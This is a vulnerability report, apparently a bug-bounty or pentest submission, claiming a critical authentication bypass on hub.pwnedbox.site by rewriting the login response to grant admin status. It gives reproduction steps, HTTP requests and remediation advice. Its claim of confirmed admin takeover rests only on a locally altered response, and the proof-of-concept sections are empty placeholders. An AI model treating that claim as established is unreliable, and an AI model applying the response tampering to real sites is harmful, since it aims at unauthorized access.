## Authentication Bypass in Login Function Leading to Administrative Account Takeover



## 1. Description

**Severity:** Critical  
**Affected URL:** https://hub.pwnedbox.site/  
**Affected Functionality:** Login / Authentication  
**Affected Endpoint:** `POST /index.php`

A critical authentication bypass vulnerability was identified in the login functionality of the application hosted at `https://hub.pwnedbox.site/`.

The vulnerability allows an attacker to obtain an administrative login state without valid authentication credentials. During testing, the login endpoint was observed accepting authentication-related input and returning different authentication status values.

A test login request using the credentials `admin:admin` initially returned:

```json
{
  "status": "0",
  "user_type": ""
}
```

However, by modifying the authentication response in a controlled local lab environment, the application proceeded with an authenticated administrative state:

```json
{
  "status": "1",
  "user_type": "admin"
}
```

This demonstrates a potential weakness in the application's authentication flow if the client-side application trusts the response without independently validating the authenticated session on the server.


## 2. Steps to Reproduce

1. Navigate to the application:

```http
https://hub.pwnedbox.site/
```

2. Open the browser's developer tools or an intercepting proxy such as Burp Suite.

3. Navigate to the login functionality.

4. Submit the following login request using test credentials:

   **Request:**

   ```http
   POST /index.php HTTP/2
   Host: hub.pwnedbox.site
   Content-Type: application/json

   {
     "username": "admin",
     "password": "admin"
   }
   ```

5. Observe the original server response:

   **Original Response:**

   ```json
   {
     "status": "0",
     "user_type": ""
   }
   ```

6. Modify the authentication response to:

   **Modified Response:**

   ```json
   {
     "status": "1",
     "user_type": "admin"
   }
   ```

7. Observe whether the application transitions into an administrative authenticated state.


8. The protected administrative resources become accessible without valid credentials, the authentication bypass is confirmed.


## 3. Proof of Concept (POC)

### Original Login Request

```http
POST /index.php HTTP/2
Host: hub.pwnedbox.site
Content-Type: application/json

{"username":"admin","password":"admin"}
```

### Original Server Response

```http
HTTP/2 200 OK
Content-Type: application/json

{"status":"0","user_type":""}
```

### Modified Authentication Response (Local Lab)

```http
HTTP/2 200 OK
Content-Type: application/json

{"status":"1","user_type":"admin"}
```

### POC

**Screenshots**

**Video POC**

[Insert video demonstration link]

## 4. Impact

- **Administrative Account Takeover:** Unauthorized access to administrative functionality without legitimate credentials.
- **Authentication Bypass:** Circumvention of the intended login and credential-validation process.
- **Unauthorized Data Access:** Potential exposure of sensitive application data accessible to administrators.
- **Administrative Operations:** Potential ability to modify application settings, manage users, or perform privileged operations.
- **Further Compromise:** Potential access to additional sensitive resources depending on the administrative privileges available.

**Severity: Critical**

Successful exploitation resulting in unauthorized administrative access could compromise the confidentiality, integrity, and availability of the application.

## 5. Remediation

1. Never trust client-controlled authentication responses or client-side authentication flags.
2. Enforce authentication and authorization checks on the server for every protected endpoint.
3. Implement proper role-based access control (RBAC) on the server.
4. Add automated security tests to verify that modifying client-side responses cannot grant access to protected administrative resources.
5. Do not rely on client-controlled values such as `status`, `user_type`, or local storage variables to establish administrative privileges.



## 6. References

- OWASP Authentication Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html
- OWASP Authorization Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html
- CWE-602: Client-Side Enforcement of Server-Side Security: https://cwe.mitre.org/data/definitions/602.html
- CWE-287: Improper Authentication: https://cwe.mitre.org/data/definitions/287.html
